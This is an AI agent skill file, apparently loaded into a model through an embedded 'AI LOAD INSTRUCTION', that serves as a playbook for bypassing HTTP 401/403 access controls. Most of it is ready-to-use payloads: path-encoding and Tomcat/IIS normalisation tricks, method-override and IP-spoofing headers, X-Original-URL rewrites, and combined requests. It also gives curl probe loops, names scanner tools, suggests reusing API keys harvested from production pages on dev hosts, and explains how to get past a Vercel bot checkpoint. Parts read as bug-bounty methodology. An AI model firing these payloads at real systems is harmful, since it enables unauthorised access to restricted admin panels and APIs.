---
name: 401-403-bypass-techniques
description: >-
  401/403 bypass playbook. Use when encountering access-denied responses on admin panels, API endpoints, or restricted paths. Covers path manipulation, HTTP method tampering, header injection, protocol downgrade, and automated bypass tools.
---

# SKILL: 401/403 Bypass Techniques — Expert Attack Playbook

> **AI LOAD INSTRUCTION**: Comprehensive 401/403 forbidden bypass techniques. Covers path normalization tricks, HTTP method override, header-based bypasses (X-Original-URL, X-Forwarded-For), protocol version tricks, and combination attacks. Base models typically know 2-3 header bypasses but miss the full matrix of path manipulation variants and verb+path combos.

## 0. RELATED ROUTING

- [authbypass-authentication-flaws](../authbypass-authentication-flaws/SKILL.md) — broader auth bypass (login flaws, session handling)
- [waf-bypass-techniques](../waf-bypass-techniques/SKILL.md) — when bypass is WAF-specific rather than access control
- [http-host-header-attacks](../http-host-header-attacks/SKILL.md) — Host header manipulation for routing bypass
- [request-smuggling](../request-smuggling/SKILL.md) — smuggle past access controls entirely
- [http2-specific-attacks](../http2-specific-attacks/SKILL.md) — h2c smuggling to bypass proxy ACLs

---

## 1. PATH MANIPULATION BYPASSES

The core idea: the reverse proxy/WAF checks one path format, but the backend normalizes differently.

### 1.1 Trailing Slash / Missing Slash

```
/admin      → 403
/admin/     → 200  ✓ (trailing slash)
/admin/.    → 200  ✓ (trailing dot)
```

### 1.2 Case Sensitivity

```
/admin      → 403
/Admin      → 200  ✓
/ADMIN      → 200  ✓
/aDmIn      → 200  ✓
```

Works when: proxy rule is case-sensitive but backend is case-insensitive (common on Windows/IIS).

### 1.3 URL Encoding

```
/admin          → 403
/%61dmin        → 200  ✓ (encode 'a')
/admi%6e        → 200  ✓ (encode 'n')
/%61%64%6d%69%6e → 200  ✓ (full encode)
```

### 1.4 Double URL Encoding

```
/admin              → 403
/%2561dmin          → 200  ✓ (%25 = %, decoded twice: %61 → a)
/admin%252f         → 200  ✓
/admin..%252f       → 200  ✓
```

### 1.5 Unicode / UTF-8 Encoding

```
/admin          → 403
/admi%C0%AE     → 200  ✓ (overlong UTF-8 for '.')
/admi%C0%6E     → 200  ✓ (overlong encoding)
/%C0%AFadmin    → 200  ✓ (overlong '/')
```

### 1.6 Dot-Segment / Path Traversal

```
/admin          → 403
/./admin        → 200  ✓
//admin         → 200  ✓
/admin/./       → 200  ✓
/.//admin       → 200  ✓
/admin..;/      → 200  ✓ (Tomcat path parameter)
```

### 1.7 Null Byte

```
/admin          → 403
/admin%00       → 200  ✓
/admin%00.json  → 200  ✓
/%00/admin      → 200  ✓
```

### 1.8 Path Parameter Injection

```
/admin          → 403
/admin;foo=bar  → 200  ✓ (Tomcat/Java treats ; as path param)
/admin;         → 200  ✓
/admin;x        → 200  ✓
```

### 1.9 Trailing Special Characters

```
/admin%20 (space)  /admin%09 (tab)   /admin? (empty query)
/admin.json        /admin.html       /admin/~
```

### 1.10 Backslash (Windows/IIS)

```
/admin\    /admin\..\/    \..\admin
```

### 1.11 Combined Path Tricks

```
///admin///    /./admin/./    /admin/..;/admin (Tomcat)    /%2e/admin
```

---

## 2. HTTP METHOD BYPASS

### 2.1 Direct Method Change

```
GET  /admin → 403
POST /admin → 200  ✓
PUT  /admin → 200  ✓
PATCH /admin → 200  ✓
DELETE /admin → 200  ✓
OPTIONS /admin → 200  ✓ (may leak allowed methods)
TRACE /admin → 200  ✓ (may reflect headers — XST)
HEAD /admin → 200  ✓ (same as GET but no body — confirms access)
```

### 2.2 Method Override Headers

When the proxy blocks by method, but the backend reads override headers:

```http
GET /admin HTTP/1.1
X-HTTP-Method-Override: PUT

GET /admin HTTP/1.1
X-Method-Override: POST

GET /admin HTTP/1.1
X-HTTP-Method: DELETE

POST /admin HTTP/1.1
X-HTTP-Method-Override: PATCH
_method=PUT  (in POST body — Rails, Laravel)
```

### 2.3 Custom / Invalid Methods

```
FOOBAR /admin HTTP/1.1     → some ACLs only check GET/POST
GETS /admin HTTP/1.1       → typo-like methods may bypass
CONNECT /admin HTTP/1.1    → proxy may tunnel
PROPFIND /admin HTTP/1.1   → WebDAV method
MOVE /admin HTTP/1.1       → WebDAV method
```

---

## 3. HEADER-BASED BYPASS

### 3.1 URL Rewrite Headers (Nginx/IIS)

These headers tell the backend the "real" URL, bypassing proxy-level path checks:

```http
GET / HTTP/1.1
X-Original-URL: /admin

GET / HTTP/1.1
X-Rewrite-URL: /admin
```

The proxy sees `GET /` (allowed), but the backend routes to `/admin`.

### 3.2 IP Spoofing Headers (Whitelist Bypass)

Headers to try (each with values `127.0.0.1`, `10.0.0.1`, `0.0.0.0`, `::1`):

```http
X-Forwarded-For | X-Real-IP | X-Originating-IP | X-Remote-IP
X-Remote-Addr | X-Client-IP | True-Client-IP | Cluster-Client-IP
X-ProxyUser-IP | X-Custom-IP-Authorization | Forwarded: for=127.0.0.1
```

IP encoding variants: `0177.0.0.1` (octal), `2130706433` (decimal), `0x7f000001` (hex), `localhost`

### 3.3 Other Header Tricks

```http
Referer: https://target.com/admin     # Referrer check bypass
Origin: https://target.com             # Origin check bypass
Host: localhost                         # Host header manipulation
X-Forwarded-Host: localhost            # Forwarded host
Content-Type: application/json         # Content-type switch
X-Requested-With: XMLHttpRequest       # AJAX flag
```

---

## 4. PROTOCOL VERSION BYPASS

```http
# HTTP/1.0 (some ACLs only apply to HTTP/1.1)
GET /admin HTTP/1.0

# HTTP/0.9 (extremely legacy — no headers)
GET /admin

# HTTP/2 pseudo-header tricks
:method: GET
:path: /admin
:authority: target.com
# See ../http2-specific-attacks/SKILL.md for H2-specific bypasses
```

---

## 5. VERB TAMPERING + PATH COMBINATION

Combine multiple techniques for higher success rate:

```http
POST / HTTP/1.1                          # method override + URL rewrite
X-Original-URL: /admin
X-HTTP-Method-Override: GET

GET /%61dmin HTTP/1.1                    # IP spoof + path encoding
X-Forwarded-For: 127.0.0.1

GET /Admin HTTP/1.0                      # protocol + case + IP spoof
X-Forwarded-For: 127.0.0.1
```

---

## 6. TECHNOLOGY-SPECIFIC BYPASSES

| Server | Key Tricks |
|---|---|
| **Apache** | `/admin/` (trailing slash), `/.admin` (dot prefix), `/admin%0d` (CR) |
| **Nginx** | `/Admin` (case), `/admin../` (normalization), `X-Original-URL: /admin` |
| **IIS/ASP.NET** | `/admin;.css` (path param+ext), `/admin\` (backslash), `/admin::$DATA` (ADS), `/admin%20` |
| **Tomcat/Java** | `/admin;foo` (path param), `/admin..;/` (traversal), `/;/admin` (empty param) |
| **Spring** | `/admin.anything` (suffix matching, older), `/admin/` (trailing slash) |

---

## 7. AUTOMATED TOOLS

| Tool | Purpose | URL |
|---|---|---|
| **byp4xx** | Comprehensive 403 bypass scanner | github.com/lobuhi/byp4xx |
| **403bypasser** | Automated header/path/method bypass | github.com/sting8k/403bypasser |
| **dirsearch** | Directory brute-force with encoding variants | github.com/maurosoria/dirsearch |
| **feroxbuster** | Recursive content discovery | github.com/epi052/feroxbuster |
| **Burp Intruder** | Custom payload lists for manual testing | portswigger.net |

### byp4xx usage

```bash
# Basic usage
./byp4xx.sh https://target.com/admin

# Output shows all attempted bypasses and their response codes
# 200/301/302 responses = potential bypass found
```

---

## 7.5 STOP EARLY — EDGE/LB-LEVEL DENIAL IS NOT BYPASSABLE

Before burning time on the full matrix, fingerprint WHERE the 401/403 originates.
If the denial happens at a cloud load balancer / edge proxy — before the request
reaches any application — path/method/header tricks CANNOT help, because there is
no backend path-normalization mismatch to exploit. Recognize and move on.

Tells that it's edge/LB-level (unbypassable — abandon the path):
- `server: awselb/2.0` (AWS ALB), `server: AmazonS3`, CloudFront/`X-Amz-Cf-*`,
  Google `X-GFE-*`, Azure `X-Azure-Ref` on the DENYING response.
- `server: istio-envoy` with a body that is **literally** `RBAC: access denied`
  (19 bytes, `text/plain`) → Istio/Envoy **AuthorizationPolicy** deny at the sidecar.
  Same class of edge rule as the ALB authenticate action; no path/method/header trick
  passes it, because the request never reaches an application container.
- **Vercel Security Checkpoint**: `429` on *every* path — `/`, `/health`, a random
  nonexistent path, everything — with no `Retry-After` and no `x-ratelimit-*`. It is a
  per-IP JS challenge, not the app's rate limiter, so backing off and retrying with plain
  `urllib`/`curl` never clears it and slowing the sweep only wastes time. Only a
  JS-capable browser (visible Edge/Chrome over CDP) gets past; re-check the same host there
  before recording anything as "rate limited".
- **Vercel Deployment Protection (SSO)**: `401` on every path with a Vercel login page body
  and/or `vercel_auth_enabled`, `_vercel_sso_nonce`, `vercel.com/sso-api` references. This
  is a team-membership gate in front of the whole deployment — no path/header trick reaches
  the app, and preview/`uat` hosts are the usual place to meet it. Dead end; record and move on.
- **Identical** status + byte-length body on EVERY path (`/`, `/health`, `/api`,
  `/login`, `/actuator/health`, `/%2e`, garbage paths) → one fixed rule, not routing.
- **Identical** denial across ALL methods (GET/POST/PUT/OPTIONS/HEAD/PATCH).
- Tiny static body (e.g. `"Unauthorized"`, 12 bytes) with no app framework headers,
  no `WWW-Authenticate`, no redirect to an SSO/login page.
- All IP-spoof + URL-rewrite headers (`X-Forwarded-For: 127.0.0.1`, `X-Original-URL`,
  `X-Rewrite-URL`, `True-Client-IP`, `X-Forwarded-Host`) return the same code.

This is an ALB **authenticate action** / fixed-response listener rule, an Istio
AuthorizationPolicy, or a WAF deny. The request is rejected before backend code runs.
Verdict: dead end for bypass — pivot to a different asset or to auth-flaw /
SSRF-from-inside approaches instead. Do NOT report "missing bypass" — there's nothing
to report.

**Is the denial one exact path or a whole prefix?** Probe a subpath that cannot exist
(`/api/nulltest-<random>`). If that *also* returns the identical denial, the rule is a
**prefix rule** (`/api/*`) — every variant under it is dead in one shot, so stop
enumerating endpoints there and move to a different host. If the nonexistent subpath
returns the app's own 404 instead, the rule names that exact path and the rest of the
space is still live.

## 7.6 FALSE BYPASS — the app answers 200 for unknown paths

A variant that flips 403 → 200 is **not** a bypass until you prove the 200 is the
restricted resource. Catch-all routes (Next.js / React Router / Express SPA fallback)
return **200 with the app shell for EVERY unknown path**, so case, dot-segment,
double-slash, `%2f` and `;`-parameter variants all "succeed" identically without
reaching any backend logic.

**Calibrate against a garbage control first.** Request a path that certainly does not
exist (`/definitely-not-real-<random>`) and hash the response body. Any candidate variant
whose body hashes **identically** to the garbage control is the catch-all, not a bypass —
discard it. Only a 200 whose body *differs* from the control merits follow-up.

Same discipline for exposed-file and source-map probes: a `200` on `/.env`,
`/package.json` or `/<chunk>.js.map` that arrives as `content-type: text/html` and hashes
like the garbage control is the app shell, not a leak. Confirm **content-type and body
hash** before believing an exposed file, then grep the body for a real secret pattern —
otherwise you will "find" a `.env` on every SPA on the internet.

Fast probe:
```bash
H=target.host; UA='Mozilla/5.0'
curl -sI -A "$UA" "https://$H/" | grep -iE 'server|www-authenticate|location|x-amz|x-azure|x-gfe'
for p in / /health /api /login /nonexistent-$RANDOM; do
  echo "$p -> $(curl -s -A "$UA" -o /dev/null -w '%{http_code}/%{size_download}b' https://$H$p)"
done   # identical code+size on all = fixed rule = stop
```

## 7.7 SIBLING-ENVIRONMENT MIRROR — prod denies, `dev-`/`sit-`/`uat-` answers

When the denial on the prod path is an edge/WAF deny (§7.5) and the estate is a large org, check
whether the same API exists in a sibling environment **before** declaring the path dead:
`api.` → `dev-api.` / `api-dev.` / `sit-api.` / `uat-api.` / `stg-api.` / `apidev.`; `gateway.` →
`dev-gateway.` / `sit-gateway.` / `uat-gateway.`; `www.` → `www-uat.` / `uat.`.

- A **200 there is not a bypass of the prod denial** — it is a different host with a different edge
  policy. Report only if that host is itself in scope and the bug reproduces there; otherwise it is
  a *development* copy of the route, useful for learning the request schema, error codes and
  validation messages you will need once the prod rule is understood.
- Enterprise estates frequently leave the dev/sit gateway **without** the prod WAF rule but **with
  the same API-key check**, so a key harvested from the prod page often authenticates there. Same
  key accepted on both = a config observation, not a finding on its own.
- If the WAF fires **only on payload content** (HTML/script inside a JSON body → 403, the same
  request with plain text → 200), it is an input-inspection rule, not an auth boundary: stop
  replaying the payload — every try buys an IP penalty of minutes — and test the logic with benign
  values instead.
- Confirm the sibling is the *same* application (same error envelope, same headers) before treating
  a dev result as evidence about prod; a shared hostname suffix is not shared code.

## 7.8 OBJECT-LEVEL 403 — DIFFERENTIAL CONTROL, CSRF, AND ROLE-GATED FAMILIES

A 403 on `/resource/{id}` with your own valid session is an **authorization** answer, not a
path/header puzzle. Work in this order — it costs a fraction of the matrix below and tells you
whether there is anything to bypass at all.

**1. Build the differential before you build a payload.** Replay the *same* route with (a) the
target object id and (b) an object id you legitimately own. Identical `(status, length)` on both
= the ownership check is real and works; stop, the object is not reachable this way. `200` for
the target and `403` for your own is the only shape that is a finding. This one control retires
the entire path/method/header matrix for that route — run it first, not after 40 payloads.

**1b. Calibrate the denial with two negative controls.** (a) Replay the route with an id that
cannot exist (`<PREFIX>-ZZZZZZZZ`). If the nonexistent id answers the *same* 403 as the target,
the check is a route-level policy that fires before any datastore lookup — so the 403 is not an
existence oracle, and id guessing / encoding variants under that route buy nothing. (b) Replay a
nonexistent subpath under the same prefix (`/programs/{pid}/zzz-nope`). Same 403 as the real
siblings ⇒ the whole prefix is policy-gated at the application and every endpoint under it is
dead in one shot; stop enumerating there. Only a 404 on a negative control proves the rule is
per-resource and the rest of the space is still live.

**1c. Read 405 vs 403 to learn which verbs actually exist.** Routing answers `405` when the path
matches but no handler serves that method, while the authz layer answers `403` only *after* a
handler matches. On `/triage/submission/{id}`, GET/POST/PUT/PATCH returning 405 with DELETE
returning 403 proves exactly one write handler exists and is role-gated — the rest of the verbs
do not exist at all. Enumerate verbs before assuming a family is uniformly protected, and do not
report the 405s as denials.

**2. Read the 403 in the right layer.** Same-host `403` from the app (HTML error page, JSON
envelope) is an application authz decision: path tricks and IP headers are pointless, move up to
identity/role. A `403` from the edge (`server: awselb`, CloudFront, `X-Amz-Cf-*`) is §7.5 — stop.

**3. Normalization probe (one request, high information).** Append `/..;/` to a route you can
already call successfully. If it answers the **parent collection**, the server normalizes
dot-segments and the app's router — not the proxy — decides the resource. That tells you a
traversal-shaped bypass is at least mechanically possible; then try reaching the protected
controller from an anonymous-allowed prefix (`/api/public/x/..;/..;/protected/{id}`,
`..%3b`, `%2f`). If the authz decision is still made on the normalized path you get the same
403, and that is a definitive negative — record it and stop.

**4. CSRF failures masquerade as auth failures.** Before concluding a write is blocked, check the
anti-CSRF contract: for double-submit cookies the header value must equal the cookie value
**URL-decoded**. Sending the raw encoded cookie (`%3D`, `%2F` inside) yields
`401 CSRF token validation failed` — identical to a permission problem, and it silently voids
every write test in the session. Decode first (`urllib.parse.unquote`), retry, and only then read
the real status; a `400` validation body means CSRF and authz both passed.

**5. Session cookie names are part of the scheme.** Renaming a working session cookie to another
app's cookie name (`__Host-Intigriti.Web.Researcher` → `…Web.Company`) answers `401`, not `403`:
the session store is keyed to the cookie name/scheme, so cookie-name swapping is not a role
bypass on that stack. Cheap to test, and knowing it stops you from repeating the idea.

**6. Tenant/platform claims: spam the matrix, but derive the names from the IdP.** Fetch
`/.well-known/openid-configuration` and use `claims_supported` as the header-name candidate list
(the tenant claim is usually something like `ehplatform_id`, `tenant_id`, `org_id`,
`X-<Product>-Platform-Id`) and `scopes_supported` as the **escalation target list**: a scope such
as `company_api`, `core_platform:write`, `admin`, `support_api` tells you exactly which privileged
API family exists and what to aim at. Then send each header × each candidate id (program id,
company id, every UUID harvested from the object you already own) and print **only the non-403
results** — a uniform 403 across the matrix is a solid negative result worth recording.

When all six come back negative, the finding is not here: the remaining work is acquiring a role,
tenant, or token (second account, invited account, IdP scope, provider-side bug), not more
payloads. State that plainly instead of continuing to fuzz.

## 8. DECISION TREE

```
Got 401 or 403 on a path?
│
├── FIRST: fingerprint origin (§7.5). Edge/LB-level (awselb/CloudFront/GFE/
│   istio-envoy, uniform code+size on all paths+methods)? → NOT bypassable, pivot.
│   Before believing any 403→200 variant, diff its body against a garbage-path
│   control (§7.6) — catch-all routes answer 200 with the shell for everything.
│
├── Try PATH MANIPULATION first (highest success rate)
│   ├── /path/      (trailing slash)
│   ├── /PATH       (case change)
│   ├── /path%20    (trailing space)
│   ├── /./path     (dot segment)
│   ├── //path      (double slash)
│   ├── /path;x     (path parameter — Java/Tomcat)
│   ├── /path..;/   (Tomcat specific)
│   ├── /%2e/path   (encoded dot)
│   ├── /path%00    (null byte)
│   ├── /path%23    (encoded hash)
│   └── Result? → 200 = bypass found
│
├── Path tricks failed → Try METHOD BYPASS
│   ├── POST/PUT/PATCH/DELETE/OPTIONS
│   ├── HEAD (same as GET without body)
│   ├── X-HTTP-Method-Override: PUT
│   └── TRACE (may reflect auth headers — XST)
│
├── Method tricks failed → Try HEADER BYPASS
│   ├── X-Original-URL: /path      (Nginx/IIS rewrite)
│   ├── X-Rewrite-URL: /path       (same concept)
│   ├── X-Forwarded-For: 127.0.0.1 (IP whitelist)
│   ├── X-Real-IP: 127.0.0.1
│   ├── True-Client-IP: 127.0.0.1
│   └── Referer: https://target.com/path
│
├── Header tricks failed → Try PROTOCOL BYPASS
│   ├── HTTP/1.0 instead of 1.1
│   ├── HTTP/2 h2c smuggling (../http2-specific-attacks/)
│   └── WebSocket upgrade
│
├── Single techniques failed → Try COMBINATIONS
│   ├── Method + Path: POST /PATH/
│   ├── Header + Path: X-Forwarded-For + /path%20
│   ├── All three: POST + X-Original-URL + IP headers
│   └── Protocol + Path: HTTP/1.0 + encoded path
│
├── All bypasses failed → Consider ALTERNATIVE APPROACHES
│   ├── Request smuggling (../request-smuggling/) → smuggle past ACL
│   ├── SSRF (../ssrf-server-side-request-forgery/) → access from server
│   ├── IDOR (../idor-broken-object-authorization/) → access data directly
│   └── Auth flaws (../authbypass-authentication-flaws/) → login bypass
│
└── Automated scan with byp4xx / 403bypasser for completeness
```

---

## 9. QUICK REFERENCE — KEY PAYLOADS

```http
# Top 10 quick-wins (try these first)
GET /admin/     HTTP/1.1        # trailing slash
GET /Admin      HTTP/1.1        # case change
GET /admin%20   HTTP/1.1        # trailing space
GET /./admin    HTTP/1.1        # dot segment
GET //admin     HTTP/1.1        # double slash
POST /admin     HTTP/1.1        # method change
GET / HTTP/1.1                  # X-Original-URL bypass
X-Original-URL: /admin
GET /admin HTTP/1.1             # IP whitelist bypass
X-Forwarded-For: 127.0.0.1
GET /admin;.css HTTP/1.1        # IIS path param
GET /admin..;/ HTTP/1.1         # Tomcat bypass
```
